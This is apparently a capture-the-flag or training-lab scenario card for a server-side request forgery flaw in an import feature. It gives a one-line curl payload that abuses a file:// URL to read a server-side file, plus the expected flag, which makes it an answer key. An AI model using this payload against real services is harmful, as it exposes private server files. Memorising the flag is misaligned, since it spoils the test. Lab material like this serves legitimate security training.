# Scenario 083 — SSRF via file:// in import-data feature

**Port:** 8083 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SSRF-FILE

`curl 'http://localhost:8083/import?source=file:///flag.txt'`.

## Flag
`FLAG{da6ecb6765f8520f2969509c6eb777b3}`
